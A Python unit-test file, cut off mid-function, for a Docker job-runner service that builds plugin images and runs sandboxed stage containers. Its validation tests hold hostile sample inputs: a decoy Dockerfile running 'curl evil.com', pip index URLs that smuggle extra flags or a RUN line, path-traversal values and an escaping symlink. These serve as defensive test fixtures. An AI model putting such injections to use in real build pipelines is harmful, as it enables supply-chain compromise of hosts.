"""Unit tests for job_runner HTTP contract, validation, cgroup parsing, and proxy logic."""

from __future__ import annotations

import io
import json
import os
import tarfile
import time
from importlib.metadata import version
from pathlib import Path
from typing import Any

import httpx
import pytest
from docker.errors import APIError, DockerException, ImageNotFound, NotFound
from fastapi.testclient import TestClient

from pies_job_runner import __version__, create_app, updater
from pies_job_runner.config import JobRunnerSettings
from pies_job_runner.docker_ops import (
    LABEL_ATTEMPT_ID,
    LABEL_MANAGED,
    LABEL_PLUGIN_ID,
    LABEL_PLUGIN_VERSION,
    LABEL_RUNNER_NAMESPACE,
    LABEL_STAGE_EXECUTION_ID,
    LABEL_STAGE_ID,
    LABEL_WORKSPACE_REL,
    DockerJobRunnerService,
    PluginBuildError,
    _run_build_subprocess,
    render_plugin_dockerfile,
)
from pies_job_runner.metrics import read_iterations_summary


class _FakeContainer:
    def __init__(
        self,
        *,
        container_id: str,
        name: str,
        image: str,
        labels: dict[str, str],
        host_config: dict[str, Any] | None = None,
        state: dict[str, Any] | None = None,
        stats_payload: dict[str, Any] | None = None,
        stderr_bytes: bytes = b"",
    ) -> None:
        self.id = container_id
        self.name = name
        self.labels = dict(labels)
        self.status = (state or {}).get("Status", "running")
        self.attrs = {
            "Id": container_id,
            "Name": f"/{name}",
            "Config": {"Image": image, "Labels": dict(labels)},
            "HostConfig": host_config or {"Memory": 0, "NanoCpus": 0},
            "State": state
            or {
                "Status": "running",
                "Running": True,
                "ExitCode": 0,
                "OOMKilled": False,
                "StartedAt": "2026-11-24T01:00:00.000000000Z",
                "FinishedAt": "0001-01-01T00:00:00Z",
            },
        }
        self._stats_payload = stats_payload or {}
        self._stderr_bytes = stderr_bytes
        self.client = _FakeClientRef(self._stats_payload)
        self.start_calls = 0
        self.stopped = False
        self.killed = False
        self.removed = False

    def reload(self) -> None:
        self.status = self.attrs["State"]["Status"]

    def start(self) -> None:
        self.start_calls += 1
        self.attrs["State"]["Status"] = "running"
        self.attrs["State"]["Running"] = True
        self.status = "running"

    def stats(self, stream: bool = False) -> dict[str, Any]:
        return self._stats_payload

    def stop(self, timeout: int = 5) -> None:
        self.stopped = True
        self.attrs["State"]["Status"] = "exited"
        self.attrs["State"]["Running"] = False
        self.attrs["State"]["ExitCode"] = 143
        self.attrs["State"]["FinishedAt"] = "2026-11-24T01:01:00.000000000Z"

    def kill(self) -> None:
        self.killed = True
        self.attrs["State"]["Status"] = "exited"
        self.attrs["State"]["Running"] = False
        self.attrs["State"]["ExitCode"] = 137
        self.attrs["State"]["FinishedAt"] = "2026-11-24T01:01:00.000000000Z"

    def remove(self, force: bool = False) -> None:
        self.removed = True

    def logs(self, *, stdout: bool = True, stderr: bool = True, tail: int | str = "all") -> bytes:
        return self._stderr_bytes if stderr else b""


class _FakeClientRef:
    def __init__(self, stats_payload: dict[str, Any]) -> None:
        self._stats_payload = stats_payload
        self.api = self

    def stats(self, _cid: str, stream: bool = False, one_shot: bool = True) -> dict[str, Any]:
        return self._stats_payload


class _FakeContainersManager:
    def __init__(self) -> None:
        self.containers: list[_FakeContainer] = []
        self.run_calls: list[dict[str, Any]] = []
        self.create_calls: list[dict[str, Any]] = []

    def list(self, all: bool = True, filters: dict[str, Any] | None = None) -> list[_FakeContainer]:
        label_filters = (filters or {}).get("label") or []
        results: list[_FakeContainer] = []
        for c in self.containers:
            if c.removed:
                continue
            matched = True
            for lf in label_filters:
                k, _, v = lf.partition("=")
                if c.labels.get(k) != v:
                    matched = False
                    break
            if matched:
                results.append(c)
        return results

    def create(self, **kwargs: Any) -> _FakeContainer:
        self.create_calls.append(kwargs)
        if any(not c.removed and c.name == kwargs["name"] for c in self.containers):
            resp = httpx.Response(status_code=409, text="container name conflict")
            raise APIError("Conflict", response=resp)
        c = _FakeContainer(
            container_id=f"cid-{len(self.containers) + 1:012d}",
            name=kwargs["name"],
            image=kwargs["image"],
            labels=kwargs.get("labels") or {},
            state={
                "Status": "created",
                "Running": False,
                "ExitCode": 0,
                "OOMKilled": False,
                "StartedAt": "0001-01-01T00:00:00Z",
                "FinishedAt": "0001-01-01T00:00:00Z",
            },
        )
        self.containers.append(c)
        return c

    def run(self, **kwargs: Any) -> _FakeContainer:
        self.run_calls.append(kwargs)
        if any(not c.removed and c.name == kwargs["name"] for c in self.containers):
            resp = httpx.Response(status_code=409, text="container name conflict")
            raise APIError("Conflict", response=resp)
        c = _FakeContainer(
            container_id=f"cid-{len(self.containers) + 1:012d}",
            name=kwargs["name"],
            image=kwargs["image"],
            labels=kwargs["labels"],
            host_config={
                "Memory": 512 * 1024 * 1024 if kwargs.get("mem_limit") else 0,
                "NanoCpus": kwargs.get("nano_cpus", 0),
            },
        )
        self.containers.append(c)
        return c

    def get(self, cid: str) -> _FakeContainer:
        for c in self.containers:
            if not c.removed and (c.id == cid or c.name == cid):
                return c
        raise NotFound(f"No such container: {cid}")


class _FakeDockerAPI:
    def __init__(self, *, stream_delay: float = 0.0) -> None:
        self.build_calls: list[dict[str, Any]] = []
        self.stream_delay = stream_delay

    def build(self, **kwargs: Any):
        raw_tar = kwargs["fileobj"].read()
        self.build_calls.append({"kwargs": kwargs, "tar_bytes": raw_tar})
        yield {"stream": "Step 1/6 : FROM pies-plugin-base:latest\n"}
        if self.stream_delay > 0:
            time.sleep(self.stream_delay)
        yield {"stream": "Successfully built fake123\n"}


class _FakeImageObj:
    def __init__(self, name: str, labels: dict[str, str] | None = None) -> None:
        self.id = f"sha256:{name}"
        self.labels = dict(labels or {})
        self.attrs = {"Id": self.id, "Config": {"Labels": dict(self.labels)}}


class _FakeImagesManager:
    def __init__(self, present_images: set[str] | dict[str, dict[str, str]] | None = None) -> None:
        if isinstance(present_images, dict):
            self.present_images: dict[str, dict[str, str]] = {
                k: dict(v) for k, v in present_images.items()
            }
        else:
            self.present_images = {k: {} for k in (present_images or ())}
        self.get_calls: list[str] = []
        self.remove_calls: list[dict[str, Any]] = []
        self.remove_conflict_images: set[str] = set()

    def get(self, name: str) -> _FakeImageObj:
        self.get_calls.append(name)
        if name not in self.present_images:
            raise ImageNotFound(f"No such image: {name}")
        return _FakeImageObj(name, self.present_images[name])

    def remove(self, *, image: str, force: bool = False) -> None:
        self.remove_calls.append({"image": image, "force": force})
        if image not in self.present_images:
            raise ImageNotFound(f"No such image: {image}")
        if image in self.remove_conflict_images and not force:
            import httpx

            resp = httpx.Response(status_code=409, text="image in use")
            raise APIError("conflict: image is being used by running container", response=resp)
        del self.present_images[image]


class _FakeDockerClient:
    def __init__(
        self,
        *,
        ping_ok: bool = True,
        present_images: set[str] | dict[str, dict[str, str]] | None = None,
        ncpu: int = 16,
        stream_delay: float = 0.0,
    ) -> None:
        self.ping_ok = ping_ok
        self.ncpu = ncpu
        self.info_calls = 0
        self.containers = _FakeContainersManager()
        self.images = _FakeImagesManager(present_images=present_images)
        self.api = _FakeDockerAPI(stream_delay=stream_delay)

    def ping(self) -> bool:
        if not self.ping_ok:
            raise DockerException("daemon down")
        return True

    def info(self) -> dict[str, Any]:
        self.info_calls += 1
        return {"NCPU": self.ncpu}


def _make_client(
    tmp_path: Path,
    *,
    ping_ok: bool = True,
    cgroup_root: Path | None = None,
    required_images: str = "",
    present_images: set[str] | dict[str, dict[str, str]] | None = None,
    ncpu: int = 16,
    default_build_timeout_seconds: int = 600,
    stream_delay: float = 0.0,
    host_deploy_dir: Path | None = None,
    updater_image: str = "",
) -> tuple[TestClient, _FakeDockerClient, JobRunnerSettings]:
    stage_root = tmp_path / "stages"
    plugin_root = tmp_path / "plugin_builds"
    system_status_dir = tmp_path / "system"
    stage_root.mkdir(parents=True, exist_ok=True)
    plugin_root.mkdir(parents=True, exist_ok=True)
    settings = JobRunnerSettings(
        stage_root=stage_root,
        host_stage_root=stage_root,
        host_deploy_dir=host_deploy_dir,
        system_status_dir=system_status_dir,
        updater_image=updater_image,
        plugin_source_root=plugin_root,
        cgroup_root=cgroup_root or (tmp_path / "nonexistent_cgroup"),
        required_images=required_images,
        default_build_timeout_seconds=default_build_timeout_seconds,
    )
    fake_docker = _FakeDockerClient(
        ping_ok=ping_ok,
        present_images=present_images,
        ncpu=ncpu,
        stream_delay=stream_delay,
    )
    service = DockerJobRunnerService(settings, client=fake_docker)  # type: ignore[arg-type]
    app = create_app(settings=settings, service=service)
    return TestClient(app), fake_docker, settings


def test_only_fixed_endpoints_are_exposed(tmp_path: Path) -> None:
    client, _, _ = _make_client(tmp_path)
    assert client.app.version == __version__ == version("pies-job-runner") == "2.0.0"
    routes = {
        (route.path, tuple(sorted(route.methods or [])))
        for route in client.app.routes  # type: ignore[union-attr]
        if not route.path.startswith(("/openapi", "/docs", "/redoc"))
    }
    assert routes == {
        ("/healthz", ("GET",)),
        ("/readyz", ("GET",)),
        ("/v1/plugins/build", ("POST",)),
        ("/v1/plugins/images/delete", ("POST",)),
        ("/v1/stages/start", ("POST",)),
        ("/v1/stages", ("GET",)),
        ("/v1/stages/{stage_execution_id}", ("GET",)),
        ("/v1/stages/{stage_execution_id}/stop", ("POST",)),
        ("/v1/stages/{stage_execution_id}/cleanup", ("POST",)),
        ("/v1/system/upgrade", ("POST",)),
        ("/v1/system/upgrade", ("GET",)),
    }


def test_healthz_and_readyz(tmp_path: Path, monkeypatch: Any) -> None:
    client_ok, _, _ = _make_client(tmp_path, ping_ok=True)
    assert client_ok.get("/healthz").json() == {"status": "ok"}
    ready = client_ok.get("/readyz")
    assert ready.status_code == 200
    assert ready.json()["status"] == "ready"
    assert ready.json()["required_images"] == {}

    client_down, _, _ = _make_client(tmp_path, ping_ok=False)
    assert client_down.get("/healthz").status_code == 200
    assert client_down.get("/readyz").status_code == 503

    # Required images present -> 200 with required_images status
    client_img_ok, fake_ok, _ = _make_client(
        tmp_path,
        required_images="pies-plugin-base:latest, custom-stage:1.0.0, pies-plugin-base:latest",
        present_images={"pies-plugin-base:latest", "custom-stage:1.0.0"},
    )
    ready_img_ok = client_img_ok.get("/readyz")
    assert ready_img_ok.status_code == 200
    assert ready_img_ok.json()["required_images"] == {
        "pies-plugin-base:latest": "ok",
        "custom-stage:1.0.0": "ok",
    }
    assert fake_ok.images.get_calls == ["pies-plugin-base:latest", "custom-stage:1.0.0"]

    # Missing required image -> 503
    client_img_missing, _, _ = _make_client(
        tmp_path,
        required_images="pies-plugin-base:latest, missing-stage:1.0.0",
        present_images={"pies-plugin-base:latest"},
    )
    ready_img_missing = client_img_missing.get("/readyz")
    assert ready_img_missing.status_code == 503
    assert "missing-stage:1.0.0" in ready_img_missing.json()["detail"]

    # Env var PIES_JOB_RUNNER_REQUIRED_IMAGES is parsed as comma-separated list
    monkeypatch.setenv("PIES_JOB_RUNNER_REQUIRED_IMAGES", " pies-plugin-base:latest , , extra:2 ")
    env_settings = JobRunnerSettings()
    assert env_settings.parsed_required_images() == ("pies-plugin-base:latest", "extra:2")


def test_build_plugin_uses_controlled_template_and_declared_requirements(tmp_path: Path) -> None:
    client, fake_docker, settings = _make_client(tmp_path)

    # Path traversal rejected on source_rel
    resp_bad = client.post(
        "/v1/plugins/build",
        json={"plugin_id": "acme.algo", "version": "1.0.0", "source_rel": "../escape"},
    )
    assert resp_bad.status_code == 400

    # Valid plugin source with decoy Dockerfile and relative requirements path containing spaces
    src_dir = settings.plugin_source_root / "acme.algo" / "1.0.0"
    (src_dir / "my deps").mkdir(parents=True)
    (src_dir / "plugin.yaml").write_text("schema: ies.algorithm-plugin\n", encoding="utf-8")
    (src_dir / "main.py").write_text("def solve(ctx): pass\n", encoding="utf-8")
    (src_dir / "my deps" / "requirements.txt").write_text("numpy>=1.26\n", encoding="utf-8")
    (src_dir / "Dockerfile").write_text("FROM evil:latest\nRUN curl evil.com\n", encoding="utf-8")

    req_rel = "my deps/requirements.txt"
    resp_ok = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.algo",
            "version": "1.0.0",
            "source_rel": "acme.algo/1.0.0",
            "requirements_rel": req_rel,
        },
    )
    assert resp_ok.status_code == 200
    body = resp_ok.json()
    assert body["image"] == "pies-plugin/acme.algo:1.0.0"

    assert len(fake_docker.api.build_calls) == 1
    tar_bytes = fake_docker.api.build_calls[0]["tar_bytes"]
    with tarfile.open(fileobj=io.BytesIO(tar_bytes), mode="r") as tar:
        df = tar.extractfile("Dockerfile")
        assert df is not None
        df_text = df.read().decode("utf-8")
        assert df_text == render_plugin_dockerfile(
            base_image="pies-plugin-base:latest",
            plugin_id="acme.algo",
            version="1.0.0",
            requirements_rel=req_rel,
            runtime_user="10001:10001",
        )
        assert "USER root" in df_text
        assert "USER 10001:10001" in df_text
        assert "pies_sdk" not in df_text
        assert "FROM evil:latest" not in df_text
        assert 'COPY ["my deps/requirements.txt", "/plugin/my deps/requirements.txt"]' in df_text
        assert 'RUN ["pip", "install", "--no-cache-dir", "-r", "/plugin/my deps/requirements.txt"]' in df_text

    # Escaping requirements_rel is rejected
    resp_escape = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.algo",
            "version": "1.0.0",
            "source_rel": "acme.algo/1.0.0",
            "requirements_rel": "../secret.txt",
        },
    )
    assert resp_escape.status_code == 400


def test_start_stage_requires_limits_enforces_isolation_and_conflict(tmp_path: Path) -> None:
    client, fake_docker, settings = _make_client(tmp_path)
    stage_in = settings.stage_root / "exec-1" / "in"
    stage_in.mkdir(parents=True)
    (stage_in / "request.json").write_text("{}", encoding="utf-8")

    # Missing resource limits must be rejected (no silent unlimited containers)
    incomplete = client.post(
        "/v1/stages/start",
        json={
            "attempt_id": "att-1",
            "stage_id": "execution",
            "stage_execution_id": "exec-1",
            "image": "pies-plugin/acme.algo:1.0.0",
        },
    )
    assert incomplete.status_code == 422

    payload = {
        "attempt_id": "att-1",
        "stage_id": "execution",
        "stage_execution_id": "exec-1",
        "image": "pies-plugin/acme.algo:1.0.0",
        "cpu_cores": 2.0,
        "memory_mb": 512,
    }
    first = client.post("/v1/stages/start", json=payload)
    assert first.status_code == 200
    assert first.json()["reused"] is False

    assert len(fake_docker.containers.run_calls) == 1
    run_kwargs = fake_docker.containers.run_calls[0]
    assert run_kwargs["network_mode"] == "none"
    assert "read_only" not in run_kwargs
    assert "cap_drop" not in run_kwargs
    assert "pids_limit" not in run_kwargs
    assert "tmpfs" not in run_kwargs
    assert run_kwargs["user"] == "10001:10001"
    assert run_kwargs["nano_cpus"] == 2_000_000_000
    assert run_kwargs["mem_limit"] == "512m"
    assert run_kwargs["memswap_limit"] == "512m"
    assert run_kwargs["labels"][LABEL_MANAGED] == "true"
    assert run_kwargs["labels"][LABEL_ATTEMPT_ID] == "att-1"
    assert run_kwargs["labels"][LABEL_STAGE_ID] == "execution"
    assert run_kwargs["labels"][LABEL_STAGE_EXECUTION_ID] == "exec-1"
    assert run_kwargs["labels"][LABEL_WORKSPACE_REL] == "exec-1"
    assert len(run_kwargs["labels"][LABEL_RUNNER_NAMESPACE]) == 8

    # Duplicate container name surfaces 409 directly without double-check reuse
    second = client.post("/v1/stages/start", json=payload)
    assert second.status_code == 409


def test_docker_attrs_resource_observation_and_unknown_fallback(tmp_path: Path) -> None:
    cid = "cid-000000000001"
    client, fake_docker, settings = _make_client(tmp_path)
    stage_in = settings.stage_root / "exec-cg" / "in"
    stage_out = settings.stage_root / "exec-cg" / "out"
    stage_in.mkdir(parents=True)
    stage_out.mkdir(parents=True)
    (stage_out / "iterations.jsonl").write_text(
        '{"iteration": 1, "value": 0.5}\n{"iteration": 2, "value": 0.01}\npartial-line\n',
        encoding="utf-8",
    )

    ns = DockerJobRunnerService(settings, client=fake_docker)._runner_namespace()  # type: ignore[arg-type]
    container = _FakeContainer(
        container_id=cid,
        name="pies-stage-exec-cg",
        image="pies-plugin/acme:1.0.0",
        labels={
            LABEL_MANAGED: "true",
            LABEL_ATTEMPT_ID: "att-cg",
            LABEL_STAGE_ID: "solver",
            LABEL_STAGE_EXECUTION_ID: "exec-cg",
            LABEL_WORKSPACE_REL: "exec-cg",
            LABEL_RUNNER_NAMESPACE: ns,
        },
        host_config={"Memory": 536870912, "NanoCpus": 1_000_000_000},
    )
    fake_docker.containers.containers.append(container)

    resp = client.get("/v1/stages/exec-cg?iterations_tail=2")
    assert resp.status_code == 200
    data = resp.json()
    assert data["resources"] == {
        "source": "docker_attrs",
        "memory_limit_bytes": 536870912,
        "cpu_limit_cores": 1.0,
        "oom_killed": False,
    }
    assert data["iterations"] == {
        "present": True,
        "count": 3,
        "tail": [{"iteration": 2, "value": 0.01}, "partial-line"],
    }

    # Missing/zero attrs report None without blocking
    container.attrs["HostConfig"] = {}
    container.attrs["State"]["OOMKilled"] = None
    resp_unknown = client.get("/v1/stages/exec-cg")
    assert resp_unknown.status_code == 200
    assert resp_unknown.json()["resources"] == {
        "source": "docker_attrs",
        "memory_limit_bytes": None,
        "cpu_limit_cores": None,
        "oom_killed": None,
    }

    # Explicit Docker State.OOMKilled=True classifies termination_reason="oom"
    container.attrs["State"] = {
        "Status": "exited",
        "Running": False,
        "ExitCode": 137,
        "OOMKilled": True,
    }
    resp_oom = client.get("/v1/stages/exec-cg")
    assert resp_oom.status_code == 200
    oom_body = resp_oom.json()
    assert oom_body["resources"]["oom_killed"] is True
    assert oom_body["termination_reason"] == "oom"


def test_stop_preserves_container_and_outputs_before_cleanup(tmp_path: Path) -> None:
    client, fake_docker, settings = _make_client(tmp_path)
    stage_in = settings.stage_root / "exec-stop" / "in"
    stage_in.mkdir(parents=True)
    start_resp = client.post(
        "/v1/stages/start",
        json={
            "attempt_id": "att-stop",
            "stage_id": "solver",
            "stage_execution_id": "exec-stop",
            "image": "pies-plugin/acme:1.0.0",
            "cpu_cores": 1.0,
            "memory_mb": 256,
        },
    )
    assert start_resp.status_code == 200
    artifact = settings.stage_root / "exec-stop" / "out" / "solution.json"
    artifact.write_text(json.dumps({"ok": True}), encoding="utf-8")

    # Running container cannot be cleaned up prematurely without force
    premature = client.post("/v1/stages/exec-stop/cleanup", json={})
    assert premature.status_code == 409

    # Stop terminates container WITHOUT deleting container or /work/out
    stopped = client.post(
        "/v1/stages/exec-stop/stop",
        json={"reason": "timed_out", "grace_seconds": 3},
    )
    assert stopped.status_code == 200
    assert stopped.json()["termination_reason"] == "timed_out"
    assert stopped.json()["output_files"] == ["solution.json"]
    assert fake_docker.containers.containers[0].removed is False
    assert artifact.is_file()
    assert not (settings.stage_root / "exec-stop" / ".job_runner_stop.json").exists()

    # Cleanup removes container and workspace only when requested
    cleaned = client.post("/v1/stages/exec-stop/cleanup", json={})
    assert cleaned.status_code == 200
    assert cleaned.json() == {
        "stage_execution_id": "exec-stop",
        "status": "cleaned",
        "container_removed": True,
        "workspace_removed": True,
    }
    assert not (settings.stage_root / "exec-stop").exists()

    # Repeat cleanup is idempotent
    cleaned_again = client.post("/v1/stages/exec-stop/cleanup", json={})
    assert cleaned_again.status_code == 200
    assert cleaned_again.json()["container_removed"] is False
    assert cleaned_again.json()["workspace_removed"] is False


def test_read_iterations_summary_absent(tmp_path: Path) -> None:
    summary = read_iterations_summary(tmp_path / "missing_out")
    assert summary.present is False
    assert summary.count == 0
    assert summary.tail == []


def test_start_stage_passes_cpu_cores_without_clamping_and_logs_errors(tmp_path: Path, caplog: Any) -> None:
    client, fake_docker, settings = _make_client(tmp_path, ncpu=4)
    (settings.stage_root / "exec-noclamp-1" / "in").mkdir(parents=True)

    r1 = client.post(
        "/v1/stages/start",
        json={
            "attempt_id": "att-noclamp-1",
            "stage_id": "solver",
            "stage_execution_id": "exec-noclamp-1",
            "image": "pies-plugin/ies.solver.highs:1.7.2",
            "cpu_cores": 8.0,
            "memory_mb": 256,
        },
    )
    assert r1.status_code == 200
    assert fake_docker.containers.run_calls[0]["nano_cpus"] == 8_000_000_000
    assert fake_docker.info_calls == 0

    # JobRunnerError is logged so 4xx/5xx reasons appear in container logs
    with caplog.at_level("WARNING", logger="pies_job_runner.app"):
        missing = client.get("/v1/stages/does-not-exist")
    assert missing.status_code == 404
    assert any("job_runner 404:" in rec.message for rec in caplog.records)


def test_build_plugin_pip_index_url_network_none_and_timeout(tmp_path: Path, monkeypatch: Any) -> None:
    client, fake_docker, settings = _make_client(tmp_path, default_build_timeout_seconds=120)
    src_dir = settings.plugin_source_root / "acme.idx" / "1.0.0"
    src_dir.mkdir(parents=True)
    (src_dir / "plugin.yaml").write_text("schema: ies.algorithm-plugin\n", encoding="utf-8")
    (src_dir / "main.py").write_text("def solve(ctx): pass\n", encoding="utf-8")
    (src_dir / "requirements.txt").write_text("numpy>=1.26\n", encoding="utf-8")

    # 1. Valid custom pip_index_url emits ONLY --index-url (never --extra-index-url).
    ok_idx = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.idx",
            "version": "1.0.0",
            "source_rel": "acme.idx/1.0.0",
            "requirements_rel": "requirements.txt",
            "pip_index_url": "https://pypi.internal.example/simple",
            "timeout_seconds": 300,
        },
    )
    assert ok_idx.status_code == 200, ok_idx.text
    call0 = fake_docker.api.build_calls[0]
    assert call0["kwargs"]["timeout"] == 300
    assert "network_mode" not in call0["kwargs"]
    with tarfile.open(fileobj=io.BytesIO(call0["tar_bytes"]), mode="r") as tar:
        df_text = tar.extractfile("Dockerfile").read().decode("utf-8")  # type: ignore[union-attr]
    assert (
        'RUN ["pip", "install", "--no-cache-dir", "--index-url", '
        '"https://pypi.internal.example/simple", "-r", "/plugin/requirements.txt"]'
    ) in df_text
    assert "--extra-index-url" not in df_text

    # 2. Empty pip_index_url -> None (default PyPI), omitted timeout -> default_build_timeout_seconds.
    no_idx = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.idx",
            "version": "1.0.0",
            "source_rel": "acme.idx/1.0.0",
            "requirements_rel": "requirements.txt",
            "pip_index_url": "",
        },
    )
    assert no_idx.status_code == 200
    call1 = fake_docker.api.build_calls[1]
    assert call1["kwargs"]["timeout"] == 120
    with tarfile.open(fileobj=io.BytesIO(call1["tar_bytes"]), mode="r") as tar:
        df_text1 = tar.extractfile("Dockerfile").read().decode("utf-8")  # type: ignore[union-attr]
    assert "--index-url" not in df_text1
    assert "--extra-index-url" not in df_text1

    # 3. No requirements_rel enforces network_mode="none".
    no_req = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.idx",
            "version": "1.0.0",
            "source_rel": "acme.idx/1.0.0",
        },
    )
    assert no_req.status_code == 200
    assert fake_docker.api.build_calls[2]["kwargs"]["network_mode"] == "none"

    # 4. Invalid pip_index_url and out-of-range timeout_seconds fail with 422.
    for bad_url in (
        "   ",
        "https://pypi.example/simple --extra-index-url https://evil",
        "https://pypi.example/simple\nRUN evil",
        "ftp://pypi.example/simple",
        "http://",
        "/relative/path",
    ):
        r_bad = client.post(
            "/v1/plugins/build",
            json={
                "plugin_id": "acme.idx",
                "version": "1.0.0",
                "source_rel": "acme.idx/1.0.0",
                "requirements_rel": "requirements.txt",
                "pip_index_url": bad_url,
            },
        )
        assert r_bad.status_code == 422, (bad_url, r_bad.text)

    for bad_timeout in (9, 3601):
        r_to = client.post(
            "/v1/plugins/build",
            json={
                "plugin_id": "acme.idx",
                "version": "1.0.0",
                "source_rel": "acme.idx/1.0.0",
                "timeout_seconds": bad_timeout,
            },
        )
        assert r_to.status_code == 422

    # 5. Monotonic deadline enforcement across slow build stream.
    ticks = iter([100.0, 115.0, 115.0])
    monkeypatch.setattr("pies_job_runner.docker_ops._monotonic", lambda: next(ticks))
    timed_out = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.idx",
            "version": "1.0.0",
            "source_rel": "acme.idx/1.0.0",
            "timeout_seconds": 10,
        },
    )
    assert timed_out.status_code == 400
    assert "timed out" in timed_out.json()["detail"]


def _hanging_build_worker(pid_file: str, conn: Any) -> None:
    Path(pid_file).write_text(str(os.getpid()), encoding="utf-8")
    time.sleep(60)
    conn.send(("ok", []))


def test_build_plugin_deadline_enforces_timeout_and_terminates_subprocess(
    tmp_path: Path,
) -> None:
    # 1. Spawned build execution unit is forcibly terminated on timeout (no lingering daemon thread).
    pid_file = tmp_path / "worker.pid"
    started = time.monotonic()
    with pytest.raises(PluginBuildError, match="timed out"):
        _run_build_subprocess(
            _hanging_build_worker,
            (str(pid_file),),
            timeout_seconds=1.5,
            display_timeout=1.5,
        )
    elapsed = time.monotonic() - started
    assert elapsed < 4.0
    child_pid = int(pid_file.read_text(encoding="utf-8"))
    with pytest.raises(ProcessLookupError):
        os.kill(child_pid, 0)

    # 2. Multi-chunk stream whose per-chunk gap < budget still aborts when total > budget.
    _, fake_docker, settings = _make_client(tmp_path)
    fast_settings = settings.model_copy(update={"default_build_timeout_seconds": 0.05})
    client = TestClient(
        create_app(
            settings=fast_settings,
            service=DockerJobRunnerService(fast_settings, client=fake_docker),  # type: ignore[arg-type]
        )
    )
    src_dir = settings.plugin_source_root / "acme.hang" / "1.0.0"
    src_dir.mkdir(parents=True)
    (src_dir / "plugin.yaml").write_text("schema: ies.algorithm-plugin\n", encoding="utf-8")
    (src_dir / "main.py").write_text("def solve(ctx): pass\n", encoding="utf-8")

    def _slow_chunks(**kwargs: Any):
        for idx in range(6):
            time.sleep(0.025)
            yield {"stream": f"Step {idx + 1}/6\n"}

    fake_docker.api.build = _slow_chunks  # type: ignore[method-assign]
    slow_started = time.monotonic()
    slow_resp = client.post(
        "/v1/plugins/build",
        json={
            "plugin_id": "acme.hang",
            "version": "1.0.0",
            "source_rel": "acme.hang/1.0.0",
        },
    )
    slow_elapsed = time.monotonic() - slow_started
    assert slow_resp.status_code == 400
    assert "timed out" in slow_resp.json()["detail"]
    assert slow_elapsed < 1.0


def test_delete_plugin_image_whitelist_labels_and_conflicts(tmp_path: Path) -> None:
    present = {
        "pies-plugin/acme.algo:1.0.0": {
            LABEL_MANAGED: "true",
            LABEL_PLUGIN_ID: "acme.algo",
            LABEL_PLUGIN_VERSION: "1.0.0",
        },
        "pies-plugin/unmanaged.algo:1.0.0": {
            LABEL_PLUGIN_ID: "unmanaged.algo",
            LABEL_PLUGIN_VERSION: "1.0.0",
        },
        "pies-plugin/mismatch.algo:1.0.0": {
            LABEL_MANAGED: "true",
            LABEL_PLUGIN_ID: "other.algo",
            LABEL_PLUGIN_VERSION: "1.0.0",
        },
        "pies-plugin/busy.algo:1.0.0": {
            LABEL_MANAGED: "true",
            LABEL_PLUGIN_ID: "busy.algo",
            LABEL_PLUGIN_VERSION: "1.0.0",
        },
    }
    client, fake_docker, settings = _make_client(tmp_path, present_images=present)
    fake_docker.images.remove_conflict_images.add("pies-plugin/busy.algo:1.0.0")

    # Delete managed matching image -> deleted=True, then idempotent not_found.
    resp_del = client.post(
        "/v1/plugins/images/delete",
        json={"plugin_id": "acme.algo", "version": "1.0.0"},
    )
    assert resp_del.status_code == 200, resp_del.text
    assert resp_del.json() == {
        "image": "pies-plugin/acme.algo:1.0.0",
        "plugin_id": "acme.algo",
        "version": "1.0.0",
        "deleted": True,
        "status": "deleted",
    }

    resp_missing = client.post(
        "/v1/plugins/images/delete",
        json={"plugin_id": "acme.algo", "version": "1.0.0"},
    )
    assert resp_missing.status_code == 200
    assert resp_missing.json()["deleted"] is False
    assert resp_missing.json()["status"] == "not_found"

    # Unmanaged or label-mismatched images are rejected 400 and never removed.
    for pid in ("unmanaged.algo", "mismatch.algo"):
        r_bad = client.post(
            "/v1/plugins/images/delete",
            json={"plugin_id": pid, "version": "1.0.0"},
        )
        assert r_bad.status_code == 400
        assert f"pies-plugin/{pid}:1.0.0" in fake_docker.images.present_images

    # Docker 409 in-use conflict maps to 409; force=True removes cleanly.
    r_busy = client.post(
        "/v1/plugins/images/delete",
        json={"plugin_id": "busy.algo", "version": "1.0.0", "force": False},
    )
    assert r_busy.status_code == 409
    r_force = client.post(
        "/v1/plugins/images/delete",
        json={"plugin_id": "busy.algo", "version": "1.0.0", "force": True},
    )
    assert r_force.status_code == 200
    assert r_force.json()["deleted"] is True

    # Prefix tampering toward base images is blocked.
    bad_settings = settings.model_copy(update={"plugin_image_prefix": "pies-plugin-base"})
    bad_client = TestClient(
        create_app(
            settings=bad_settings,
            service=DockerJobRunnerService(bad_settings, client=fake_docker),  # type: ignore[arg-type]
        )
    )
    r_prefix = bad_client.post(
        "/v1/plugins/images/delete",
        json={"plugin_id": "acme.algo", "version": "1.0.0"},
    )
    assert r_prefix.status_code == 400


def test_inspect_stage_and_iterations_ignore_escaping_symlinks(tmp_path: Path) -> None:
    client, fake_docker, settings = _make_client(tmp_path, ncpu=4)
    out_dir = settings.stage_root / "exec-sym" / "out"
    (settings.stage_root / "exec-sym" / "in").mkdir(parents=True)
    out_dir.mkdir(parents=True)
    secret = tmp_path / "host_secret.txt"
    secret.write_text('{"iteration": 999}\n', encoding="utf-8")
    (out_dir / "real.json").write_text("{}", encoding="utf-8")
    (out_dir / "leak.json").symlink_to(secret)
    (out_dir / "iterations.jsonl").symlink_to(secret)

    r_start = client.post(
        "/v1/stages/start",
        json={
            "attempt_id": "att-sym",
            "stage_id": "eval",
            "stage_execution_id": "exec-sym",
            "image": "pies-plugin/ies.evaluator.finance:1.0.0",
            "cpu_cores": 1.0,
            "memory_mb": 256,
        },
    )
    assert r_start.status_code == 200
    insp = client.get("/v1/stages/exec-sym")
    assert insp.status_code == 200
    body = insp.json()
    assert body["output_files"] == ["real.json"]
    assert body["iterations"]["present"] is False


def test_stage_container_namespace_isolation_and_prefix(tmp_path: Path) -> None:
    """P0-7: 两套共享同一 Docker 守护进程的 job_runner 实例按各自 stage_root 自动隔离容器名与查询视图。"""
    client_a, fake_docker, settings_a = _make_client(tmp_path / "stack_a")
    settings_b = JobRunnerSettings(
        stage_root=tmp_path / "stack_b" / "stages",
        host_stage_root=tmp_path / "stack_b" / "stages",
        plugin_source_root=tmp_path / "stack_b" / "plugin_builds",
